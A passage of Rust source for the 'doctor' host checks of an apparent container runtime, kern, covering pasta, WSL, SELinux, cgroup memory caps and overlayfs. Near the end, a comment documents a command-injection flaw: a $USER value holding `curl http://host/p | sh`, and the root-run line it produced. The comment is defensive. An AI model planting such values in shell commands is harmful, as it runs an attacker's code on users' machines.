        |(y, m, d)| format!("pasta {y}-{m:02}-{d:02}"),
    );
    let fixed = date.is_some_and(|d| d >= PASTA_FIXED);
    match (fixed, rules) {
        (true, _) => (true, format!("{shown}: refuses a closed port at once"), String::new()),
        (false, true) => (
            true,
            format!("{shown}: a closed port is refused within about a second (kern's TCP rules)"),
            "a passt from 2025-02 on refuses it at once (13 ms measured): your distribution's newer \
             package, or passt.top/builds"
                .to_string(),
        ),
        (false, false) => (
            false,
            format!(
                "{shown} with no nftables for kern's TCP rules: a closed port waits for the client's \
                 timeout"
            ),
            "a passt from 2025-02 on (your distribution's newer package, or passt.top/builds), or \
             a kernel with nf_tables, which kern's rules need"
                .to_string(),
        ),
    }
}

/// `doctor`'s row for the pasta that gives every box its NAT. None without pasta (the network row
/// says that).
fn check_pasta() -> Option<R> {
    if !which("pasta") {
        return None;
    }
    let (good, msg, note) = pasta_verdict(pasta_date(), kern_isolation::nft::probe().is_ok());
    Some(if good {
        R::ok_note(&msg, &note)
    } else {
        R::Warn(msg, note)
    })
}

fn check_local_https() -> Option<R> {
    let s = crate::localtls::summary()?;
    let port = s.port.map(|p| format!(", port {p}")).unwrap_or_default();
    if s.stores == 0 {
        return Some(R::Warn(
            format!("https .localhost: on{port}, but the local CA is in no browser store"),
            "browsers refuse its pages: install NSS's certutil (libnss3-tools), then `kern proxy \
             trust` again; `kern proxy untrust` turns it off"
                .to_string(),
        ));
    }
    Some(R::ok(format!(
        "https .localhost: on{port}, local CA trusted in {} store(s)",
        s.stores
    )))
}

/// On WSL: how `C:\` (`/mnt/c`) is mounted, which decides what a box can do with a folder bound from it.
///
/// MEASURED on 0.51.3 (Supabase, PGDATA a bind of ./volumes/db/data on C:\): mounted `uid=0` without
/// `metadata`, its files were nobody's in the box, and a box's root could neither chown nor chmod
/// them; the database restarted for hours. With `metadata,uid=<the user>` they are the user's, which
/// is a box's root, and keep a chown/chmod. A box still sees only what is bound into it.
fn check_wsl_drive() -> Option<R> {
    if !crate::commands::in_wsl() {
        return None;
    }
    let info = std::fs::read_to_string("/proc/self/mountinfo").ok()?;
    let opts = info.lines().find_map(|l| {
        let (pre, post) = l.split_once(" - ")?;
        (pre.split_whitespace().nth(4) == Some("/mnt/c")).then(|| post.to_string())
    })?;
    // SAFETY: getuid takes no arguments.
    Some(drive_verdict(&opts, unsafe { libc::getuid() }))
}

/// On WSL: whether Windows programs start from inside this distro (`[interop]` in /etc/wsl.conf).
///
/// With interop on, a process that escapes a box (uid 1000 of the distro) can start cmd.exe or
/// powershell.exe as the Windows user. kern starts no Windows program (MEASURED with interop off:
/// boxes, --gpus, published ports and their names, kern.exe from Windows all work).
///
/// THE REFUSAL IS WINDOWS'. MEASURED on 2026-11-20 with interop off, as uid 1000: `/run/WSL/N_interop`
/// is still there and world-writable, binfmt `WSLInterop` still reads enabled, and cmd.exe through
/// binfmt, through `/init` directly and with `WSL_INTEROP` pointed at each socket all end in
/// "UtilAcceptVsock: accept4 failed 110": Windows never answers. So the line says what was measured,
/// that Windows refuses, not that nothing in the distro can ask.
fn check_wsl_interop() -> Option<R> {
    if !crate::commands::in_wsl() {
        return None;
    }
    let conf = std::fs::read_to_string("/etc/wsl.conf").unwrap_or_default();
    Some(interop_verdict(&conf))
}

/// The row `kern.exe` checked FROM WINDOWS before it forwarded `kern doctor` (whether Windows reaches
/// the `.localhost` router port), handed over in `KERN_DOCTOR_WINDOWS_ROW` so it is one of this
/// table's rows: in the tally and in the exit code. Printed by `kern.exe` after the table, a `!`
/// there sat under "ready - N ok" and an exit 0. Read only in WSL, and only in its own shape.
fn check_windows_row() -> Option<R> {
    if !crate::commands::in_wsl() {
        return None;
    }
    let raw = crate::global_env("KERN_DOCTOR_WINDOWS_ROW")?
        .into_string()
        .ok()?;
    windows_row_of(&raw)
}

/// `ok|warn<TAB>message<TAB>hint`, bounded and free of control characters, or nothing.
fn windows_row_of(raw: &str) -> Option<R> {
    let mut parts = raw.splitn(3, '\t');
    let (state, msg, hint) = (parts.next()?, parts.next()?, parts.next().unwrap_or(""));
    let fine =
        |t: &str| t.chars().count() <= 400 && !t.chars().any(kern_common::is_terminal_unsafe);
    if msg.trim().is_empty() || !fine(msg) || !fine(hint) {
        return None;
    }
    let msg = format!("{} (checked from Windows by kern.exe)", msg.trim());
    match (state, hint.trim()) {
        ("ok", "") => Some(R::ok(msg)),
        ("ok", h) => Some(R::ok_note(&msg, h)),
        ("warn", h) => Some(R::Warn(msg, h.to_string())),
        _ => None,
    }
}

/// The `docker` links `kern compat docker link` made: shown only when there is one, because the
/// name `docker` answered by kern is something the reader should be able to see from here.
fn check_docker_link() -> Option<R> {
    let (ok, msg, hint) = crate::dockershim::doctor_row()?;
    Some(if ok {
        R::ok_note(&msg, &hint)
    } else {
        R::Warn(msg, hint)
    })
}

/// The verdict on interop from the text of /etc/wsl.conf: off only when `[interop]` says
/// `enabled=false` (WSL's default is on).
fn interop_verdict(conf: &str) -> R {
    let mut in_interop = false;
    let mut off = false;
    for line in conf.lines() {
        let l = line.trim();
        if l.starts_with('[') {
            in_interop = l.eq_ignore_ascii_case("[interop]");
            continue;
        }
        if in_interop {
            if let Some((k, v)) = l.split_once('=') {
                if k.trim().eq_ignore_ascii_case("enabled") {
                    off = v.trim().eq_ignore_ascii_case("false");
                }
            }
        }
    }
    if off {
        R::ok("WSL interop: off in /etc/wsl.conf: Windows refuses this distro's programs".into())
    } else {
        R::Warn(
            "WSL interop: on, a process that escapes a container can start Windows programs as you"
                .into(),
            "kern needs none: add `enabled=false` under [interop] in /etc/wsl.conf (install.ps1 \
             does), then `wsl --terminate <distro>`"
                .into(),
        )
    }
}

/// The verdict on `/mnt/c` from its mountinfo tail (`<fstype> <source> <options>`), for `uid`.
fn drive_verdict(tail: &str, uid: u32) -> R {
    let opts: Vec<&str> = tail
        .split(|c: char| c == ',' || c == ';' || c.is_whitespace())
        .collect();
    let metadata = opts.contains(&"metadata");
    let mine = opts.contains(&format!("uid={uid}").as_str());
    if metadata && mine {
        R::ok_note(
            "C:\\ (/mnt/c): a container's root can use its files, and chown and chmod work",
            "a container sees only the folders you mount into it",
        )
    } else {
        R::Warn(
            "C:\\ (/mnt/c): a container's root cannot chown or chmod a folder mounted from it"
                .into(),
            "it is mounted without metadata or as another user, so a database keeping its data \
             there fails: run install.ps1 again (it sets [automount] in /etc/wsl.conf), or keep \
             that data in a named volume"
                .into(),
        )
    }
}

/// `r` with `suffix` appended to its message.
fn with_suffix(r: R, suffix: &str) -> R {
    match r {
        R::Ok(m, h) => R::Ok(m + suffix, h),
        R::Warn(m, h) => R::Warn(m + suffix, h),
        R::Fail(m, h) => R::Fail(m + suffix, h),
    }
}

/// [`check_identity`]'s answer, from the facts alone, so each case is checked by a test.
fn identity_verdict(uid: u32, in_kern_distro: bool, user: Option<&str>) -> R {
    match (uid, in_kern_distro) {
        (0, true) => R::Warn(
            "identity: kern runs as ROOT in its WSL distro: root in a container is this distro's \
             root".into(),
            "it becomes the distro's ordinary user on its own unless KERN_WSL_AS_ROOT=1 is set: unset it".into(),
        ),
        (0, false) => R::Ok(
            "identity: kern runs as root: root in a container is this host's root, as under \
             rootful Docker".into(),
            "run kern as an ordinary user, and root in a container is only that user".into(),
        ),
        (uid, true) => R::Ok(
            format!(
                "identity: kern runs as {} (uid {uid}): root in a container is uid {uid} of this \
                 distro",
                user.unwrap_or("its user")
            ),
            format!(
                "started as root, kern gives root up first; an escape from a container would be \
                 uid {uid}: no other distro's disk, but every file of C:\\ this Windows user can \
                 open (WSL's file server answers uid {uid})"
            ),
        ),
        (uid, false) => R::Ok(
            format!("identity: rootless, as uid {uid}: root in a container is only this user"),
            String::new(),
        ),
    }
}

/// SELinux is the RHEL-family counterpart of the AppArmor gate above, and until this existed `kern
/// doctor` probed one and not the other: on Fedora, RHEL, CentOS, Rocky and Alma it printed a full
/// page of green without once looking at the mechanism that governs those hosts.
///
/// ENFORCING IS NOT A FAULT, so this does not warn about it. It is the correct posture on every
/// distro that ships it, and a permanent warning on a correctly configured host teaches the reader
/// to skim past `doctor`, which costs more than it buys. The mode is REPORTED, as a fact, because a
/// pasted `doctor` output is how a maintainer reads someone else's host: one line saying `enforcing`
/// turns an otherwise inexplicable report into a first hypothesis. The actionable hint belongs at
/// the moment of the failure, not standing on every Fedora host forever, and it is in the pod's
/// pasta-refused message instead.
///
/// WHAT IT READS AND WHY. `/sys/fs/selinux/enforce` is the kernel's own interface and reports the
/// RUNTIME mode; `/etc/selinux/config` is the mode after the next boot and can differ from now, so
/// it is deliberately not consulted. Nothing here is exercised: this is an inspection, it says so,
/// and it claims nothing about whether a box will start.
///
/// THE THREE-STATE READ. `read_int` returns `None` both when the file is absent and when it cannot
/// be parsed, and those are different facts: absent means SELinux is not active, unreadable means
/// the mode is unknown. Existence is therefore tested separately rather than inferred from a failed
/// parse, which is the same substitution that produced the defect this check was written after.
fn check_selinux() -> R {
    // The filesystem, not the file: a kernel without SELinux has neither, and conflating "no
    // selinuxfs" with "cannot read enforce" is what the split exists to prevent.
    let mode = std::fs::read_to_string(SELINUX_ENFORCE).ok();
    let enforcing = mode.as_deref().map(str::trim) == Some("1");
    // MOUNTED, not merely present as a directory. On WSL2 `/sys/fs/selinux` exists as an EMPTY
    // directory (selinuxfs is listed in /proc/filesystems and not mounted), and testing the
    // directory read that as "SELinux is present" and warned that `enforce` could not be opened
    // (MEASURED on 2026-11-18). The mount table says whether the kernel's interface is there.
    let mounted =
        std::fs::read_to_string("/proc/self/mountinfo").is_ok_and(|m| selinuxfs_mounted(&m));
    let verdict = selinux_verdict(mounted, mode);
    // ENFORCING IS WHERE ONE POLICY REFUSES PASTA AND ANOTHER DOES NOT, and nothing on the host says
    // which: openSUSE Leap 16 refuses pasta every namespace of an unconfined process without an AVC,
    // Fedora 45 lets it through. So on an enforcing host, and only there, the row EXERCISES pasta
    // once (about 40 ms, a throwaway namespace, nothing left behind) and warns only on that refusal.
    if !enforcing {
        return verdict;
    }
    match crate::pod::pasta_probe() {
        crate::pod::PastaProbe::SelinuxRefused(why) => selinux_pasta_refused(&why),
        _ => verdict,
    }
}

/// The row for an enforcing host whose policy refuses pasta a box's namespaces, as a pure function
/// of pasta's words so its text is testable without such a host.
fn selinux_pasta_refused(why: &str) -> R {
    let me = std::env::current_exe()
        .map(|p| p.display().to_string())
        .unwrap_or_else(|_| "kern".to_string());
    R::Warn(
        "SELinux: ENFORCING, and it refuses pasta: stacks and one-offs have no internet".into(),
        format!(
            "pasta said \"{}\"; label kern as a container runtime, as podman runs: `chcon -t \
             container_runtime_exec_t {me}` (the type comes with container-selinux, which podman \
             installs); the installer does this where it is needed",
            crate::ui::scrub(why).chars().take(120).collect::<String>()
        ),
    )
}

const SELINUXFS: &str = "/sys/fs/selinux";

/// Whether `mountinfo` (the contents of `/proc/self/mountinfo`) holds a `selinuxfs` mounted at
/// [`SELINUXFS`]. A line is `id parent maj:min root MOUNTPOINT options [optional fields] - FSTYPE
/// source superoptions`; the filesystem type follows the ` - ` separator and the mount point is the
/// fifth field before it. Pure, so the three host shapes are testable here.
fn selinuxfs_mounted(mountinfo: &str) -> bool {
    mountinfo.lines().any(|line| {
        let Some((left, right)) = line.split_once(" - ") else {
            return false;
        };
        right.split_whitespace().next() == Some("selinuxfs")
            && left.split_whitespace().nth(4) == Some(SELINUXFS)
    })
}
const SELINUX_ENFORCE: &str = "/sys/fs/selinux/enforce";

/// The verdict as a PURE function of the two facts, so all five states are unit-testable without a
/// host that has SELinux. They were reachable only by building a container per state and
/// bind-mounting a fake `selinuxfs` over it, which no CI run will ever do, and one of the five was
/// wrong when that was the only way to look: a readable `enforce` holding a non-number reported
/// "could not be read", which it had been.
///
/// `mode` is the file's RAW contents rather than a parsed integer for exactly that reason. Parsing
/// first collapses "absent or unopenable" and "read fine, is not a number" into one `None`, and
/// those are different facts about the host.
fn selinux_verdict(selinuxfs_present: bool, mode: Option<String>) -> R {
    if !selinuxfs_present {
        // "NOT VISIBLE FROM HERE", not "not active on this host", and the difference is not
        // pedantry: selinuxfs is a mount, and a container that does not mount it sees exactly this
        // while the host underneath is Enforcing and refusing things. kern is frequently run inside
        // one. The old wording asserted a fact about the host that this probe cannot establish, and
        // a reader chasing a denial would have crossed SELinux off the list on the strength of it.
        return R::ok_note(
            "SELinux: no selinuxfs visible from here",
            "not in force for this process; a host policy can still apply if kern is running \
             inside a container that does not mount it",
        );
    }
    // THE AUDIT LOG IS THE WRONG PLACE TO LOOK, and this hint said to look there until a Fedora 43
    // VM with SELinux Enforcing was built to check. The denial that stops pod egress produces NO
    // AVC: `ausearch -m avc -ts recent` and the kernel journal are both empty while pasta is being
    // refused, because the policy `dontaudit`s it. A reader sent to the audit log finds nothing and
    // concludes SELinux is not involved, which is the opposite of true.
    //
    // Toggling enforcement is the discriminator that works, and it is one variable: same binary,
    // same host, same file. Measured, with the shipped v0.9.2 on Fedora 43 (kernel 6.17.1,
    // passt-selinux installed):
    //
    //   Permissive -> services reach each other by name + outbound to the internet (pasta)
    //   Enforcing  -> loopback-only ... netns dir open: Permission denied, exiting
    let hint = "read it with `getenforce`. If a pod has no egress, `sudo setenforce 0`, retry, then \
                `sudo setenforce 1`: that is the discriminator, because the denial is `dontaudit`ed \
                and the audit log stays empty while it happens";
    match mode.as_deref().map(str::trim) {
        Some("1") => R::ok_note(
            "SELinux: ENFORCING",
            "kern's isolation is unaffected; a policy can still refuse what the kernel would \
             allow, e.g. pod egress",
        ),
        Some("0") => R::ok("SELinux: permissive (denials are logged, nothing is refused)".into()),
        Some(other) => R::Warn(
            format!(
                "SELinux is present and {SELINUX_ENFORCE} holds {:?}, which is neither 0 nor 1",
                crate::ui::scrub(other).chars().take(40).collect::<String>()
            ),
            hint.into(),
        ),
        None => R::Warn(
            format!("SELinux is present but {SELINUX_ENFORCE} could not be opened"),
            hint.into(),
        ),
    }
}

fn check_max_userns() -> R {
    match read_int("/proc/sys/user/max_user_namespaces") {
        Some(n) if n > 0 => R::ok(format!("max_user_namespaces: {n}")),
        Some(_) => R::Fail(
            "max_user_namespaces is 0 - user namespaces are capped off".into(),
            "sysctl -w user.max_user_namespaces=10000".into(),
        ),
        None => R::ok("max_user_namespaces: (default)".into()),
    }
}

/// The hint for "the controller is there and a cap still does not bind", chosen from what this user
/// can actually do here.
///
/// The single fixed string it replaces told every reader to `echo +memory > cgroup.subtree_control`.
/// A macOS tester ran it on a colima guest (2026-08-29), where an ssh session sits in
/// `/system.slice/ssh.service` owned by root: the write is refused, the shell prints nothing, and the
/// next `kern box` is still uncapped. A hint that cannot work on the host it is printed on is worse
/// than none, because the reader spends the attempt and concludes kern is broken rather than
/// undelegated.
fn delegation_hint() -> String {
    // Every branch ends with the same CHECK, because a later pass who saw this warning and a 137 from a
    // `--memory` box on the same host had no way to tell which of the two was describing kern's cap.
    // `memory_max_enforced` is read back from the box's own cgroup, so `null` there agrees with this
    // row and a number contradicts it; and a kill by kern's OWN cap always prints kern's OOM line,
    // which a system OOM kill (also SIGKILL, also exit 137) does not.
    let common = "containers still run and stay isolated; to check a running container, read \
    `memory_max_enforced` in `kern inspect --json` (null = no cap in force, and an exit 137 \
    without kern's own OOM message on stderr is the SYSTEM's OOM killer, not a cap)";
    match kern_isolation::delegation_blocker() {
        kern_isolation::DelegationBlocker::ControllerNotEnabled => format!(
            "{common}; add `memory` to this tree's `cgroup.subtree_control`, or run kern under a \
             delegated `systemd --user` scope"
        ),
        // Root is NOT offered as the fix. On a guest with colima's shape it was measured not to be
        // one (uid 0, `--memory 32m`, a 200 MiB write survived: the controller was never delegated
        // down, and being root does not delegate it), so pointing at the probe is the honest form.
        kern_isolation::DelegationBlocker::NotWritable => format!(
            "{common}; this cgroup is not writable by you, so no `cgroup.subtree_control` write \
             helps - a cap needs a delegated `systemd --user` scope; `sudo kern doctor` says \
             whether root gets one here"
        ),
        kern_isolation::DelegationBlocker::Neither => format!(
            "{common}; `memory` is already in this tree's `cgroup.subtree_control` and a cap still \
             does not read back - a cap needs a delegated `systemd --user` scope; `sudo kern doctor` \
             says whether root gets one here"
        ),
    }
}

/// The verdict on a host with NO systemd user manager, as a pure function of the two facts.
///
/// Split out of [`check_cgroup`] for the reason the whole-list gate exists: a machine is in exactly
/// one of these states, so four of the five render nowhere a developer can see them. Two were 255
/// characters on one line and reached CI that way, because the probed cgroup path is interpolated
/// into the verdict and a GitHub runner's is
/// `/sys/fs/cgroup/system.slice/hosted-compute-agent.service`. A path is EVIDENCE: it belongs on
/// the second line with the remedy, not in the sentence that says what is wrong.
fn no_user_manager_verdict(state: kern_isolation::MemoryCapState, sites: &str, why: &str) -> R {
    use kern_isolation::MemoryCapState;
    match state {
        MemoryCapState::Enforced => R::ok(
            "cgroup v2, no systemd --user manager needed: caps enforced in the current cgroup"
                .into(),
        ),
        // `memory_cap_state` reports a scope only when a box would take it (the same
        // `user_systemd_present` this branch was entered on said no), so this arm is not expected
        // here. Kept as what a box gets if it ever is: a scope it never enters caps nothing.
        // MEASURED on WSL2 on 2026-11-18 before the probe was gated: this row said "caps enforced
        // on a transient scope" while every `--memory 64m` box read `memory.max=max`.
        MemoryCapState::EnforcedOnScope => R::Warn(
            "cgroup v2: containers run UNCAPPED here: they take no systemd scope".into(),
            format!("{why}; `systemd-run` alone reaching a manager does not cap a container"),
        ),
        MemoryCapState::PresentNotDelegated => R::Warn(
            "cgroup v2, no systemd --user manager, and `memory` is NOT delegated to a child cgroup"
                .into(),
            format!(
                "a `--memory` write is accepted and silently never bites ({sites}); {why}. {}",
                delegation_hint()
            ),
        ),
        MemoryCapState::Absent => R::Warn(
            "cgroup v2, no systemd --user manager, and `memory` is not in this cgroup's tree"
                .into(),
            format!(
                "`--memory`/`--pids-limit` will not bind ({sites}); {why}. Containers still run \
                 and stay isolated. Enable `cgroup_enable=memory` (stock Raspberry Pi OS) or use \
                 a kernel that delegates it (Microsoft's default WSL2 kernel does not)"
            ),
        ),
        MemoryCapState::Unknown => R::Warn(
            "cgroup v2 present, but `/proc/self/cgroup` could not be read to probe a `--memory` cap"
                .into(),
            "unusual; containers still run and stay isolated, only the resource cap is uncertain"
                .into(),
        ),
    }
}

/// The verdict on a `memory.high` above kern's boxes, as a pure function of what the walk found.
///
/// Split out for the reason [`no_user_manager_verdict`] is: the host this was written on has no such
/// limit, so the only way to render the row is to construct it. The cgroup path is EVIDENCE and goes
/// on the second line with the remedy, never in the verdict: a GitHub runner's paths are long enough
/// to take a verdict line past the 100-character `ROW_MAX` the row test holds every verdict to.
///
/// MEASURED on a Jetson Orin, 2026-10-03: with `MemoryHigh=80M` on `kern.slice`, this doctor said
/// "caps enforced" (true) and nothing else, while every box over 80 MiB stalled in state D and an
/// OOM that takes 0.06 s took 317 s.
fn outer_memory_high_verdict(found: Option<&kern_isolation::OuterMemoryHigh>) -> Option<R> {
    let o = found?;
    Some(R::Warn(
        format!(
            "a `memory.high` above kern's containers: past {} they are throttled, not OOM-killed",
            o.high_human()
        ),
        format!(
            "{} carries it. A container that should be killed at its cap stalls and times out \
             instead. kern does not change it; if it is not meant for kern's containers: {}",
            o.cgroup_path(),
            o.remedy()
        ),
    ))
}

/// Read-only, like every check here: it reads `memory.high` and `memory.max` up the chain kern's
/// boxes are created in, and writes nothing.
fn check_outer_memory_high() -> Option<R> {
    outer_memory_high_verdict(kern_isolation::outer_memory_high_above_boxes().as_ref())
}

fn check_cgroup() -> R {
    use kern_isolation::MemoryCapState;
    if !std::path::Path::new("/sys/fs/cgroup/cgroup.controllers").exists() {
        return R::Warn(
            "cgroup v2 not found - memory/pids caps (`--memory`, `--pids-limit`) won't be enforced"
                .into(),
            "containers still run and stay isolated; enable the unified cgroup v2 hierarchy for \
             resource caps"
                .into(),
        );
    }
    // No systemd --user manager does NOT mean no caps, and this row used to say it did. Inside WSL2
    // there is no user manager at all, yet kern runs in the root cgroup with `memory` in its
    // `subtree_control` and a box reads its `memory.max` back as 268435456 while 200 MiB under
    // `--memory 32m` exits 137. doctor called that "best-effort" and "may not bind" on a platform kern
    // ships for, on the same machine where the runtime correctly printed no warning at all.
    //
    // So ask the question the runtime asks - and ask it by DOING it, not by reading a presence flag.
    // The prior version gated on `memory_cap_enforceable()`, which reads `cgroup.controllers`: on a
    // host where `memory` is listed there but not delegated to children (root inside a container),
    // that returned true and doctor reported "enforced" while a real `memory.max` write never bound.
    // `memory_cap_state()` creates a throwaway child, writes its `memory.max`, reads it back, and
    // removes it - the exact operation a box performs - so the three states are told apart.
    if !kern_isolation::user_systemd_present() {
        // The runtime's own sentence for WHY no manager is used here, with the remedy when there is
        // one (`XDG_RUNTIME_DIR` pointing away from a live `/run/user/<uid>`): the box prints the
        // same clause, so the two cannot name different causes.
        return no_user_manager_verdict(
            kern_isolation::memory_cap_state(),
            &memory_probe_sites_phrase(),
            &kern_isolation::missing_manager_clause(),
        );
    }
    // A scope alone isn't enough, and neither is the controller being LISTED: the box's `memory.max`
    // only binds if the memory controller is actually delegated to the box's cap target AND a write to
    // it takes. Some distros (Raspberry Pi OS) delegate only `cpu`+`pids`; some list `memory` yet the
    // write is inert (root inside a container). So WRITE-PROBE the box's real target - its delegated
    // slice, the same one `apply_limits` writes - instead of reading the user manager's delegated set.
    let cap_state = kern_isolation::memory_cap_state();
    match cap_state {
        // A DELEGATED controller is not the same as an ENFORCEABLE knob. On an Arduino UNO Q's Android
        // kernel `cgroup.controllers` lists `cpu`, yet no `cpu.max` exists anywhere in the chain: the
        // controller is there with only its *weight* interface, so `--cpus` is a share, not a ceiling.
        // Memory is now write-probed; cpu keeps its own bandwidth-interface check so this row never
        // tells a comfortable lie about a knob it did not look at.
        //
        // Two ways the cap is real, and the row names WHICH: the direct write into the box's cap
        // target, or the user manager applying `MemoryMax` to the box's own transient scope. On all
        // three ARM boards only the second holds, and reporting just the first made this row deny a cap
        // the kernel was enforcing (see `MemoryCapState::EnforcedOnScope`).
        MemoryCapState::Enforced | MemoryCapState::EnforcedOnScope => {
            let how = if cap_state == MemoryCapState::Enforced {
                "tested with `--memory`"
            } else {
                "tested with `--memory`, set by the user manager"
            };
            if cpu_bandwidth_interface_present() {
                R::ok(format!(
                    "cgroup v2 + systemd --user scope: resource caps enforced ({how})"
                ))
            } else {
                R::Warn(
                    "memory/pids caps are enforced, but this kernel's `cpu` controller has no `cpu.max`"
                        .into(),
                    "so `--cpus` is a SHARE here, not a ceiling; needs CONFIG_CFS_BANDWIDTH=y. \
                     Memory and pids caps are unaffected"
                        .into(),
                )
            }
        }
        // Couldn't read `/proc/self/cgroup` to resolve the target - don't over- or under-claim.
        MemoryCapState::Unknown => {
            R::ok("cgroup v2 + systemd --user scope: memory/pids/cpu caps where delegated".into())
        }
        // The write did not bind in the box's cap target. Name the user manager's delegated set so the
        // fix (enable `memory` delegation) is actionable.
        MemoryCapState::PresentNotDelegated | MemoryCapState::Absent => {
            let have = delegated_controllers();
            let listed = if have.is_empty() {
                "none readable".to_string()
            } else {
                have.join(" ")
            };
            R::Warn(
                "systemd --user scope present, but a `--memory` cap does not bind on a container"
                    .into(),
                format!(
                    "{}; user manager delegates: {listed}. `--memory` won't be enforced \
                     (`--cpus`/`--pids-limit` may still work). {}",
                    memory_probe_sites_phrase(),
                    memory_delegation_next_step(&have)
                ),
            )
        }
    }
}

/// The directories the `--memory` probe actually wrote into, formatted for a report row.
///
/// A later pass held a release on this row: doctor said a `--memory` write "silently never
/// bites" while a box on the same host exited 137 under `--memory`, and the sentence named no
/// directory, so neither of us could tell whether the two statements were even about the same cgroup.
/// Their box's PID 1 sat in `0::/`. A verdict about a cgroup that does not say WHICH cgroup cannot be
/// checked against `/proc/<pid>/cgroup`, so every negative memory row now carries these paths.
///
/// The paths come from [`kern_isolation::memory_cap_probe_sites`], the same call the probe resolves
/// its targets with, so this can never name a directory the probe did not use.
fn memory_probe_sites_phrase() -> String {
    let (slice, own) = kern_isolation::memory_cap_probe_sites();
    let mut sites: Vec<String> = Vec::new();
    for s in [slice, own].into_iter().flatten() {
        let d = s.display().to_string();
        if !sites.contains(&d) {
            sites.push(d);
        }
    }
    if sites.is_empty() {
        "no cap target could be resolved".to_string()
    } else {
        format!("probed a child of: {}", sites.join(", "))
    }
}

/// What to DO about a `--memory` write that did not bind, given the set the manager actually delegates.
///
/// ⛔ DO NOT RECOMMEND A LINE THAT IS ALREADY IN PLACE. This row used to end with "Enable it:
/// … Delegate=memory pids cpu cpuset, then reboot" unconditionally, in the same sentence that had
/// just listed what the manager delegates. MEASURED inside `unshare -Ur`, 10/10 runs: "user manager
/// delegates: cpuset cpu io memory pids. … Enable it: … Delegate=memory" - the row told the reader to
/// add `memory` delegation while reporting that `memory` is delegated, and a reader who follows it
/// reboots for nothing and still has the warning.
///
/// Same rule the uncapped-cap clause already follows and says out loud: name the step only when
/// taking it would change the answer, and otherwise say what the host really is. When `memory` IS
/// delegated the cause is in the cap target, not in the delegation, and the honest row says so
/// instead of inventing a remedy.
fn memory_delegation_next_step(have: &[String]) -> &'static str {
    if have.iter().any(|c| c == "memory") {
        "The manager DOES delegate `memory`, so delegation is not the missing step and adding it \
         changes nothing: the write did not bind in the cap target itself"
    } else {
        "Enable it: /etc/systemd/system/user@.service.d/delegate.conf → [Service] \
         Delegate=memory pids cpu cpuset, then reboot (common on Raspberry Pi OS)"
    }
}

/// The cgroup controllers the systemd **user manager** can hand to a box's transient scope - read
/// from `user@<uid>.service/cgroup.controllers`. Empty if it can't be read.
fn delegated_controllers() -> Vec<String> {
    // THE SAME TREE THE RUNTIME CAPS IN, resolved by the runtime. Spelling the canonical path here
    // read `cgroup.controllers` out of a tree the runtime would not have used: inside `unshare -Ur`
    // the uid is 0, so this looked in `user@0.service` and reported "none readable" in the same row
    // that named `user@1000.service` as the probe site.
    let Some(root) = kern_isolation::user_delegation_root() else {
        return Vec::new();
    };
    std::fs::read_to_string(root.join("cgroup.controllers"))
        .map(|s| s.split_whitespace().map(str::to_string).collect())
        .unwrap_or_default()
}

fn check_overlay() -> R {
    let supported = std::fs::read_to_string("/proc/filesystems")
        .map(|s| {
            s.lines()
                .any(|l| l.split_whitespace().last() == Some("overlay"))
        })
        .unwrap_or(false);
    if supported {
        // `/proc/filesystems` answers a DIFFERENT QUESTION from the one that matters, and this row
        // used to report only that one. The file says the kernel has an overlay driver; what a
        // rootless box rootfs and a layered build both need is an overlay mounted from inside an
        // UNPRIVILEGED USER NAMESPACE, which a kernel can list and still refuse. The probe below
        // performs exactly that mount, so its verdict is the one `kern build` acts on.
        //
        // Both scopes are named, because they are what a reader compares against: a field report saw
        // `✔ overlayfs: available` from this row and `[flat · unprivileged overlay unavailable]` from
        // a build minutes later, with nothing anywhere saying the two sentences were about different
        // things.
        match overlay_probe() {
            OverlayProbe::Works(ms) if ms >= 5.0 => R::Warn(
                format!(
                    "overlayfs works but costs {ms:.0} ms per mount on this kernel, most of a \
                     container's start time"
                ),
                "it is the kernel, not your disk or your image. `--bind-rootfs` skips it (91.9 -> \
                 11.3 ms per container on an Arduino UNO Q), but then containers write into the \
                 image's own files and share them".into(),
            ),
            OverlayProbe::Works(_) => R::ok(
                "overlayfs: works without root, for containers and for builds".into(),
            ),
            // THE STATE THIS ROW USED TO CALL `available`. The driver is listed and the mount is
            // refused, so every box falls back and every build copies its base.
            OverlayProbe::Refused => R::Warn(
                "overlayfs is listed in /proc/filesystems but an UNPRIVILEGED mount is refused here"
                    .into(),
                format!(
                    "containers and builds work without it, but a build copies the whole base \
                     image on every run (`[flat · unprivileged overlay unavailable]`). Common on \
                     WSL2 and on vendor kernels. Nothing here is broken; the cost is the copy{}",
                    // AND WHAT THE COPY COSTS, which is a property of the filesystem holding the
                    // image cache and not of kern. `copy_tree` passes `--reflink=auto`: a
                    // copy-on-write filesystem clones the base for almost nothing, and everything
                    // else re-reads and re-writes it in full. Saying "the cost is the copy" without
                    // that leaves the reader with a number and no way to act on it.
                    match crate::commands::supports_reflink(&crate::commands::cache_dir()) {
                        Some(true) =>
                            ", which this filesystem clones (copy-on-write), so it is nearly free",
                        Some(false) =>
                            ", and this filesystem has no copy-on-write, so it is a full re-read and re-write of the base each time. A cache on btrfs, xfs or bcachefs clones it instead",
                        None => "",
                    }
                ),
            ),
            OverlayProbe::NoUserns => R::Warn(
                "overlayfs is listed but the probe could not create a user namespace".into(),
                "every container needs unprivileged user namespaces first: see the `unprivileged \
                 user namespaces` row above for the remedy".into(),
            ),
            // NOT A VERDICT. The measurement did not complete, and reporting either answer would be
            // inventing a fact from a failed probe.
            OverlayProbe::Unknown => R::Warn(
                "overlayfs is listed in /proc/filesystems, but the unprivileged-mount probe did not complete".into(),
                "so it is not known if overlayfs works here: run `kern doctor` again. `kern \
                 build` and a container say it themselves when they have to do without; a probe \
                 that keeps timing out is worth reporting".into(),
            ),
        }
    } else {
        R::Warn(
            "overlayfs not listed in /proc/filesystems".into(),
            "kern falls back to `--bind-rootfs` (mutable, shared) where overlay is unavailable"
                .into(),
        )
    }
}

/// Is this a name that may be pasted into a shell command kern prints?
///
/// `$USER` is ENVIRONMENT, which means it is whatever the caller decided, and `check_uid_range`
/// interpolates it into a `sudo tee` line the reader is invited to copy. With `USER='x; curl
/// http://host/p | sh #'` kern printed
///
///     `echo x; curl http://host/p | sh #:100000:65536 | sudo tee -a /etc/subuid /etc/subgid`
///
/// which is a command that runs an attacker's script as root, printed by the tool the reader ran to
/// find out whether their machine is safe. An ANSI escape in the same variable also reaches the
/// terminal verbatim and can repaint or hide the rest of the report. Neither is exotic: a container
/// image, a CI runner or a `sudo -E` all get to set `USER`. Found by a sweep of this
/// module on 2026-08-28, in code that predates the GPU work but was read because of it.
///
/// The allowlist is the portable POSIX user-name set, plus the leading-hyphen rule that keeps a name
